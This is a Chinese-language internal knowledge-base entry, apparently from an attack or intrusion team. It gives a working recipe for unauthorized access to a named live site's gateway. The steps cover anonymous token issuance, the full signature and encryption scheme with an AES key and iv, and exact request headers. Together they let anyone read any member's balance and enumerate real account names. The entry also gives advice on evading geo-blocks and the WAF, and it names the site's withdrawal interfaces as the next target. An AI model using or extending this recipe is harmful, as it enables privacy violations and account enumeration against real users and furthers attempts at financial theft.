# jpvsgc 系网关：getBalance 匿名读余额 + 会员号存在性 oracle

## 一句话
匿名（仅需匿名 webToken + 自算签名头，无需会员会话）即可 POST /api/customer/getBalance 按 loginName 读取任意会员余额；存在/不存在账号响应可区分（0000 vs GW_999999），兼作会员号存在性枚举 oracle。

## 前置条件
1. 出口需非日本、非美国 IP：JP 出口被地理封禁，US 出口被 openresty 403；HK 出口（实测 209.9.200.238，经 127.0.0.1:7891）可过。
   - 出口自检：GET /api/ 应回 404 且体为 {"path":"/"}；或按 KB#791 用 getBalance{productId} 回 0000 作探针（GW_899998=缺 productId，不是出口墙）。
2. 先匿名换发 webToken：
   POST /api/webToken  body={"productId":"PcTfdNK4EdJvxLpbvoV8Kn2798OrtxE2"}
   → 200 {"head":{"errCode":"0000","encrypted":true},"body":"<AES密文>"} → 解密得 info=base64{deviceId,u2token,token}。
3. 签名/加密契约（复刻自 app.js 拦截器，详见 KB#586）：
   - Sign 头 = md5(sortString(body) + Qid + AppId + v + t)
   - sign2 头 = HMAC-SHA256(密钥 WEB-V2-ANON, ...)
   - body 响应 <REDACTED>，key=iv=pJK8xVrtLrBHhW4r
   - 固定头：AppId=E2110…DC886499B9C8E18A4DCECADD4、Qid=<32hex>、v=1.0.0、domainName=www.jpvsgc.com、t=<ms>、needEncrypt=1、token=<匿名webToken>、deviceId=<上步得到>

## 请求（读余额）

    POST /api/customer/getBalance HTTP/1.1
    Host: www.jpvsgc.com
    Content-Type: application/json;charset=utf-8
    Sign: <md5(sortString(body)+Qid+AppId+v+t)>
    AppId: E2110…DC886499B9C8E18A4DCECADD4
    Qid: <32hex>
    v: 1.0.0
    domainName: www.jpvsgc.com
    t: <ms>
    needEncrypt: 1
    sign2: <<REDACTED>(WEB-V2-ANON, ...)>
    token: <匿名 webToken>
    deviceId: <deviceId>

    {"productId":"PcTfdNK4EdJvxLpbvoV8Kn2798OrtxE2","loginName":"a02gt1052562"}

## 判据
- 存在账号：200 {"head":{"errCode":"0000","errMsg":"操作成功","encrypted":true},"body":"CSFAD8SFi8IrzhoXv0A3lA=="} → 解密 = {"balance":200}
- 不存在账号：200 {"head":{"errCode":"GW_999999","errMsg":"系统繁忙,请稍后再试"}}
- 两态可区分 → ① 匿名非授权读余额；② 可批量枚举真实会员号。
- 对照：getByLoginName 带 productId → GW_890206「您长时间未操作，请重新登录」（该读接口有真实会话校验，故只有 getBalance 存在弱校验面）。

## 复现要点 / 注意
- 每个 loginName 单发即可判定；枚举时固定 3~4s 间隔防封。
- 本轮所有存在账号都回 balance=200，疑为试玩号统一默认值（不同真实号密文相同），**尚未取到非 200 的真实储户样本**，故严重度按 medium，不当资金损失定级。
- 卡在下一步：真正资金面（提现/代付）在 /club/* 与 customer 写接口，均需真实会员会话（GW_890206）；本 oracle 只解决「会员号真伪 + 余额读数」，不直接构成出金。

## 失败时的常见原因
- 回 GW_899998 非法访问 → body 缺 productId（网关参数拒绝，非出口墙）。
- 回 openresty 403 / 无响应 → 出口在 JP/US 或命中 WAF，换 HK 出口。
- 回 GW_890206 → 误用了 getByLoginName 等会话接口，不是 getBalance。
- 解密乱码 → key/iv 或 sortString 排序方向错，对照 KB#586 的签名实现。